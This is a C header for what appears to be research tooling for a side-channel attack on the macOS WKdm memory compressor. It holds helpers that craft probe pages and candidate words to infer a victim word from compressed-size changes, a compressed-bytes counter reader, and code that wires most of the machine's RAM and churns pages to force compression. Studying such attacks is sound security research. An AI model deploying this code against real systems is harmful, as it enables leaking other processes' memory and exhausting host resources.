/*
 * common.h — Shared helpers for WKdm side-channel tools.
 *
 * Module map:
 *   1) Timing + sysctl helpers
 *   2) Compressor counters and attack-word helpers
 *   3) Candidate/filler/page helper utilities
 *   4) Pressure/churn infrastructure (used by real-kernel tools)
 *   5) mincore residency helper
 *
 * Typical include users:
 *   - Simulation/model tools mainly use sections 1-3.
 *   - Real attack/bench tools use sections 1-5.
 */

#ifndef COMMON_H
#define COMMON_H

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <errno.h>
#include <pthread.h>
#include <sched.h>
#include <sys/mman.h>
#include <sys/sysctl.h>
#include <mach/mach.h>
#include <mach/mach_host.h>
#include <mach/mach_time.h>

#define PAGE_SZ        16384
#define WORDS_PER_PAGE (PAGE_SZ / 4)

#define ONE_GB         ((size_t)1024 * 1024 * 1024)
#define CHURN_RAM_PCT  80

/* Fast path for vm.compressor_compressed_bytes polling. */
static int    g_cb_mib[CTL_MAXNAME];
static size_t g_cb_mib_len;
static int    g_cb_mib_ready;

/* Timing */

static mach_timebase_info_data_t g_timebase;

__attribute__((constructor))
static void init_timebase(void) {
    mach_timebase_info(&g_timebase);
    g_cb_mib_len = CTL_MAXNAME;
    g_cb_mib_ready = (sysctlnametomib(
        "vm.compressor_compressed_bytes",
        g_cb_mib, &g_cb_mib_len) == 0);
}

static inline uint64_t now_ns(void) {
    uint64_t t = mach_absolute_time();
    return t * g_timebase.numer / g_timebase.denom;
}

/* Sysctl helpers */

static inline int sysctl_u64(const char *name, uint64_t *out) {
    size_t len = sizeof(*out);
    *out = 0;
    return sysctlbyname(name, out, &len, NULL, 0);
}

static inline int sysctl_u32(const char *name, uint32_t *out) {
    size_t len = sizeof(*out);
    *out = 0;
    return sysctlbyname(name, out, &len, NULL, 0);
}

static inline uint64_t get_phys_mem(void) {
    uint64_t v;
    sysctl_u64("hw.memsize", &v);
    return v;
}

/* VM compressor state */

static inline uint64_t get_compressed_bytes(void) {
    uint64_t v = 0;
    size_t len = sizeof(v);
    if (g_cb_mib_ready &&
        sysctl(g_cb_mib, (u_int)g_cb_mib_len,
               &v, &len, NULL, 0) == 0) {
        return v;
    }
    sysctl_u64("vm.compressor_compressed_bytes", &v);
    return v;
}

/* Attack helpers (shared by simulation + real attack). Requires wkdm/wkdm.h before this header. */

#define VICTIM_POS     2048  /* victim word position (middle of 16KB page) */
#define UPPER22_MASK   0xFFFFFC00u
#define WK_BUCKET(w)   ((int)WK_HASH(w))

/* Build a stage-1 probe word from upper bits + chosen bit9 value. */
static inline uint32_t make_probe_word(uint32_t upper22,
                                        int bit9) {
    uint32_t base = upper22 & WK_HIGH_BITS_MASK;
    return base | ((bit9 & 1) ? 0x200u : 0u);
}

/*
 * Fill `out` with N incompressible MISS filler words, skipping
 * any whose hardware bucket is in avoid_mask.
 * Pass avoid_mask=0 to skip filtering.
 *
 * Words are 0x80000400, 0x80000800, ... (counter in bits 10+).
 * Each word has unique upper 22 bits -> no two share a dictionary
 * entry -> every word encodes as MISS.
 */
static inline void generate_filler(uint32_t *out, int n,
                                       uint16_t avoid_mask) {
    int filled = 0;
    for (uint32_t i = 1; filled < n; i++) {
        uint32_t w = 0x80000000 | (i << 10);
        if (avoid_mask &&
            ((1u << WK_BUCKET(w)) & avoid_mask)) {
            continue;
        }
        out[filled++] = w;
    }
}

/*
 * Generate a random victim word with unmasked lower bits.
 * Used with dual-bit9 probing to avoid the bit9 blindspot.
 */
static inline uint32_t generate_victim_word_unmasked(
    uint32_t *out_upper, int *out_hw_bucket) {
    uint32_t word;
    do {
        word = arc4random();
    } while (word == 0);
    *out_upper = word & UPPER22_MASK;
    *out_hw_bucket = WK_BUCKET(word);
    return word;
}

/*
 * Generate n_candidates upper-22-bit values that share the same
 * hardware bucket.  The true victim_upper is always included,
 * then shuffled.
 */
static inline uint32_t *generate_candidates_hw(
    uint32_t victim_upper, int victim_bucket,
    int n_candidates) {
    uint32_t *cands = (uint32_t *)malloc(
        n_candidates * sizeof(uint32_t));
    int filled = 0;
    cands[filled++] = victim_upper;
    for (uint32_t u = 1;
         u < (1u << 22) && filled < n_candidates; u++) {
        uint32_t us = u << 10;
        if (us == victim_upper) {
            continue;
        }
        if (WK_BUCKET(us) != victim_bucket) {
            continue;
        }
        cands[filled++] = us;
    }
    for (int i = n_candidates - 1; i > 0; i--) {
        int j = arc4random_uniform(i + 1);
        uint32_t tmp = cands[i];
        cands[i] = cands[j];
        cands[j] = tmp;
    }
    return cands;
}

/*
 * Prefix page layout for stage 1 (upper 22-bit recovery):
 *   [filler@0..n-1, candidate@n, zeros...,
 *    victim@VICTIM_POS, zeros...]
 *
 * When candidate and victim share the same upper-23 pattern
 * (upper22 + bit9), WKdm encodes the victim as PARTIAL instead
 * of MISS.  With n_filler=12, this tips the compressed size
 * across a hardware 64-byte boundary:
 *   match -> 64 bytes, nomatch -> 128 bytes.
 */
static inline void build_prefix_page(uint32_t *page,
                                      uint32_t cand_word,
                                      uint32_t victim_word,
                                      const uint32_t *filler,
                                      int n_filler) {
    memset(page, 0, PAGE_SZ);
    for (int i = 0; i < n_filler; i++) {
        page[i] = filler[i];
    }
    page[n_filler] = cand_word;
    page[VICTIM_POS] = victim_word;
}

/* Pressure: mlock grooming + inline churn. Wire RAM via mlock() to leave target as one of few compressible pages. Ring buffer of "churn" pages faults new SVP pages at head and MADV_DONTNEEDs old ones at tail. */

typedef struct {
    uint8_t *buf;
    size_t   pages;
    size_t   window;
    int      chunk;
    size_t   head, tail, faulted;
    uint32_t seq;
    volatile uint64_t sink;
    volatile int *stop_flag;
} churn_worker_t;

typedef struct {
    uint8_t *wired;
    size_t   wire_bytes;

    uint8_t *churn_map;
    size_t   churn_map_sz;

    churn_worker_t *workers;
    pthread_t      *threads;
    int             n_workers;
    int             n_bg_threads;
    volatile int    stop_bg;
} pressure_t;

#ifndef CHURN_BG_YIELD_ITERS
#define CHURN_BG_YIELD_ITERS 32
#endif

/*
 * Fill churn pages with a single repeated value (0x42424242)
 * so the kernel detects them as SVP (single-value pages) and
 * stores them with 0 bytes in the compressor.  This ensures
 * churn activity adds zero noise to compressed_bytes, keeping
 * CB deltas clean for measurement.
 */
static inline void churn_touch_sparse(churn_worker_t *w,
                                       uint8_t *base,
                                       int pages) {
    memset(base, 0x42, (size_t)pages * PAGE_SZ);
    (void)w;
}

static inline void churn_worker_step(churn_worker_t *w) {
    int ch = w->chunk;
    if (w->head + (size_t)ch > w->pages) {
        w->head = 0;
    }
    churn_touch_sparse(w, w->buf + w->head * PAGE_SZ, ch);
    w->head += (size_t)ch;
    w->faulted += (size_t)ch;

    while (w->faulted > w->window) {
        if (w->tail + (size_t)ch > w->pages) {
            w->tail = 0;
        }
        madvise(w->buf + w->tail * PAGE_SZ,
                (size_t)ch * PAGE_SZ, MADV_DONTNEED);
        w->tail += (size_t)ch;
        w->faulted -= (size_t)ch;
    }
}

static void *churn_worker_main(void *arg) {
    churn_worker_t *w = (churn_worker_t *)arg;
    int iters = 0;
    int yield_iters = CHURN_BG_YIELD_ITERS;
    if (yield_iters < 1) {
        yield_iters = 1;
    }
    while (!*(w->stop_flag)) {
        churn_worker_step(w);
        if (++iters >= yield_iters) {
            iters = 0;
            sched_yield();
        }
    }
    return NULL;
}

typedef struct {
    uint64_t wire_limit;
    uint64_t current_wired;
} wire_stats_t;

static inline void read_wire_stats(wire_stats_t *s) {
    memset(s, 0, sizeof(*s));

    size_t len = sizeof(s->wire_limit);
    if (sysctlbyname("vm.user_wire_limit",
                     &s->wire_limit, &len, NULL, 0) != 0) {
        s->wire_limit = 0;
    }

    vm_statistics64_data_t vm_stat;
    mach_msg_type_number_t count = HOST_VM_INFO64_COUNT;
    if (host_statistics64(mach_host_self(), HOST_VM_INFO64,
                          (host_info64_t)&vm_stat, &count) == KERN_SUCCESS) {
        s->current_wired = (uint64_t)vm_stat.wire_count * PAGE_SZ;
    }
}

/*
 * Wire max RAM and initialize the churn ring buffer.
 *
 * chunk:   pages per churn step
 * win_pct: fraction of churn buffer that stays resident
 */
static __attribute__((unused))
int setup_pressure(pressure_t *p, uint64_t phys,
                   int margin_mb, int chunk,
                   int win_pct, int n_workers) {
    memset(p, 0, sizeof(*p));
    if (chunk < 1) {
        chunk = 1;
    }
    if (n_workers < 1) {
        n_workers = 1;
    }
    if (n_workers > 32) {
        n_workers = 32;
    }

    wire_stats_t ws;
    read_wire_stats(&ws);
    if (ws.wire_limit == 0) {
        fprintf(stderr, "  mlock: failed to read vm.user_wire_limit\n");
        return -1;
    }

    size_t margin = (size_t)margin_mb * 1024 * 1024;
    uint64_t available =
        (ws.wire_limit > ws.current_wired + margin)
        ? ws.wire_limit - ws.current_wired - margin : 0;
    p->wire_bytes = (size_t)(available / PAGE_SZ) * PAGE_SZ;
    size_t max_wire = phys - ONE_GB;
    if (p->wire_bytes > max_wire) {
        p->wire_bytes = max_wire;
    }

    if (p->wire_bytes == 0) {
        fprintf(stderr, "  mlock: nothing to wire\n");
        return -1;
    }

    fprintf(stderr,
            "  mlock: limit %.2fGB, wired-now %.2fGB, target %.2fGB (%.1f%% of phys)\n",
            (double)ws.wire_limit / ONE_GB,
            (double)ws.current_wired / ONE_GB,
            (double)p->wire_bytes / ONE_GB,
            100.0 * p->wire_bytes / phys);

    size_t try_wire = p->wire_bytes;
    int mlock_ok = 0;
    static const size_t retry_floor = 512ULL * 1024ULL * 1024ULL;
    static const size_t retry_step = 128ULL * 1024ULL * 1024ULL;
    for (int attempt = 1; attempt <= 6; attempt++) {
        p->wired = (uint8_t *)mmap(
            NULL, try_wire, PROT_READ | PROT_WRITE,
            MAP_ANON | MAP_PRIVATE, -1, 0);
        if (p->wired == MAP_FAILED) {
            p->wired = NULL;
            fprintf(stderr, "  mlock mmap failed: %s\n", strerror(errno));
            return -1;
        }

        for (size_t off = 0; off < try_wire; off += PAGE_SZ) {
            p->wired[off] = 0x42;
        }

        if (mlock(p->wired, try_wire) == 0) {
            p->wire_bytes = try_wire;
            mlock_ok = 1;
            break;
        }

        int err = errno;
        munmap(p->wired, try_wire);
        p->wired = NULL;

        if (err != EAGAIN && err != ENOMEM) {
            fprintf(stderr, "  mlock failed: %s\n", strerror(err));
            return -1;
        }

        wire_stats_t now;
        read_wire_stats(&now);
        uint64_t headroom = (now.wire_limit > now.current_wired)
            ? now.wire_limit - now.current_wired : 0;
        fprintf(stderr,
                "  mlock retry %d: %s (headroom %.1fMB, trying %.2fGB)\n",
                attempt, strerror(err),
                (double)headroom / (1024.0 * 1024.0),
                (double)try_wire / ONE_GB);

        size_t next_try = 0;
        if (now.wire_limit > now.current_wired + margin) {
            uint64_t fresh_avail = now.wire_limit - now.current_wired - margin;
            next_try = (size_t)(fresh_avail / PAGE_SZ) * PAGE_SZ;
            if (next_try > max_wire) {
                next_try = max_wire;
            }
        }

        size_t stepped = (try_wire > retry_step) ? (try_wire - retry_step) : 0;
        if (next_try == 0 || next_try >= try_wire) {
            next_try = stepped;
        } else if (next_try > stepped) {
            next_try = stepped;
        }

        if (next_try < retry_floor) {
            break;
        }
        try_wire = next_try;
    }

    if (!mlock_ok) {
        fprintf(stderr, "  mlock failed after retries\n");
        return -1;
    }

    /* Churn region: CHURN_RAM_PCT% of remaining RAM. */
    size_t remaining = phys - p->wire_bytes;
    size_t churn_pages_total =
        (remaining * CHURN_RAM_PCT / 100) / PAGE_SZ;
    churn_pages_total =
        (churn_pages_total / (size_t)chunk) * (size_t)chunk;
    if (churn_pages_total < (size_t)chunk) {
        fprintf(stderr,
                "  churn setup failed: too few pages\n");
        goto fail;
    }

    if (churn_pages_total <
        (size_t)chunk * (size_t)n_workers) {
        n_workers =
            (int)(churn_pages_total / (size_t)chunk);
        if (n_workers < 1) {
            n_workers = 1;
        }
    }

    size_t pages_per_worker =
        (churn_pages_total / (size_t)n_workers
         / (size_t)chunk) * (size_t)chunk;
    if (pages_per_worker < (size_t)chunk) {
        fprintf(stderr,
                "  churn setup failed: "
                "worker slice too small\n");
        goto fail;
    }

    size_t churn_pages_used =
        pages_per_worker * (size_t)n_workers;
    p->churn_map_sz = churn_pages_used * PAGE_SZ;
    p->churn_map = (uint8_t *)mmap(
        NULL, p->churn_map_sz, PROT_READ | PROT_WRITE,
        MAP_ANON | MAP_PRIVATE, -1, 0);
    if (p->churn_map == MAP_FAILED) {
        p->churn_map = NULL;
        goto fail;
    }

    p->workers = (churn_worker_t *)calloc(
        (size_t)n_workers, sizeof(churn_worker_t));
    if (!p->workers) {
        goto fail;
    }

    p->n_workers = n_workers;
    p->n_bg_threads = n_workers - 1;
    p->stop_bg = 0;

    for (int i = 0; i < n_workers; i++) {
        churn_worker_t *w = &p->workers[i];
        w->buf = p->churn_map
                 + (size_t)i * pages_per_worker * PAGE_SZ;
        w->pages = pages_per_worker;
        w->chunk = chunk;
        w->window = (w->pages * (size_t)win_pct
                     / 100 / (size_t)chunk)
                    * (size_t)chunk;
        if (w->window < (size_t)chunk) {
            w->window = (size_t)chunk;
        }
        if (w->window > w->pages) {
            w->window = w->pages;
        }
        w->head = w->window;
        w->tail = 0;
        w->faulted = w->window;
        w->seq = (uint32_t)(i * 0x100000u);
        w->sink = 0;
        w->stop_flag = &p->stop_bg;

        for (size_t pp = 0; pp < w->window;
             pp += (size_t)chunk) {
            churn_touch_sparse(
                w, w->buf + pp * PAGE_SZ, chunk);
        }
    }

    if (p->n_bg_threads > 0) {
        p->threads = (pthread_t *)calloc(
            (size_t)p->n_bg_threads, sizeof(pthread_t));
        if (!p->threads) {
            goto fail;
        }
        for (int i = 0; i < p->n_bg_threads; i++) {
            if (pthread_create(
                    &p->threads[i], NULL,
                    churn_worker_main,
                    &p->workers[i + 1]) != 0) {
                p->n_bg_threads = i;
                goto fail;
            }
        }
    }

    fprintf(stderr,
            "  churn: workers=%d  pages/worker=%zu\n",
            n_workers, pages_per_worker);
    return 0;

fail:
    p->stop_bg = 1;
    if (p->threads) {
        for (int i = 0; i < p->n_bg_threads; i++) {
            pthread_join(p->threads[i], NULL);
        }
    }
    free(p->threads);
    p->threads = NULL;
    p->n_bg_threads = 0;
    free(p->workers);
    p->workers = NULL;
    p->n_workers = 0;
    if (p->churn_map) {
        munmap(p->churn_map, p->churn_map_sz);
        p->churn_map = NULL;
        p->churn_map_sz = 0;
    }
    if (p->wired) {
        munlock(p->wired, p->wire_bytes);
        munmap(p->wired, p->wire_bytes);
        p->wired = NULL;
        p->wire_bytes = 0;
    }
    return -1;
}

/*
 * Advance the churn ring: fault `chunk` new pages at the
 * head, MADV_FREE the same number at the tail.
 */
static inline void do_churn(pressure_t *p) {
    if (!p || !p->workers || p->n_workers < 1) {
        return;
    }
    churn_worker_step(&p->workers[0]);
}

static __attribute__((unused))
void teardown_pressure(pressure_t *p) {
    if (!p) {
        return;
    }

    p->stop_bg = 1;
    for (int i = 0; i < p->n_bg_threads; i++) {
        pthread_join(p->threads[i], NULL);
    }
    free(p->threads);
    p->threads = NULL;
    p->n_bg_threads = 0;

    free(p->workers);
    p->workers = NULL;
    p->n_workers = 0;

    if (p->wired) {
        munlock(p->wired, p->wire_bytes);
        munmap(p->wired, p->wire_bytes);
        p->wired = NULL;
        p->wire_bytes = 0;
    }
    if (p->churn_map) {
        munmap(p->churn_map, p->churn_map_sz);
        p->churn_map = NULL;
        p->churn_map_sz = 0;
    }
}

/* mincore residency check */

static inline int page_is_resident(void *addr) {
    char v = 0;
    mincore(addr, PAGE_SZ, &v);
    return v & 1;
}

#endif /* COMMON_H */
